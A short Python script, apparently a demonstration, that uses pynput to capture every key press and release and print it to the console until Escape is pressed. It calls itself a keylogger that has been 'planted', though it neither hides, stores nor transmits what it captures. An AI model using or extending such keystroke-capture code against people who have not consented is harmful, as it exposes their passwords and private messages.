from pynput import keyboard

def on_press(key):
    try:
        print(key.char)
    except AttributeError:
        print(key)

def on_release(key):
    print(f"Key released: {key}")
    if key == keyboard.Key.esc:
        print("Escape key pressed. Exiting keylogger.")
        return False

with keyboard.Listener(
        on_press=on_press,
        on_release=on_release) as listener:
    print("Keylogger planted. Press ESC to stop.")
    listener.join()
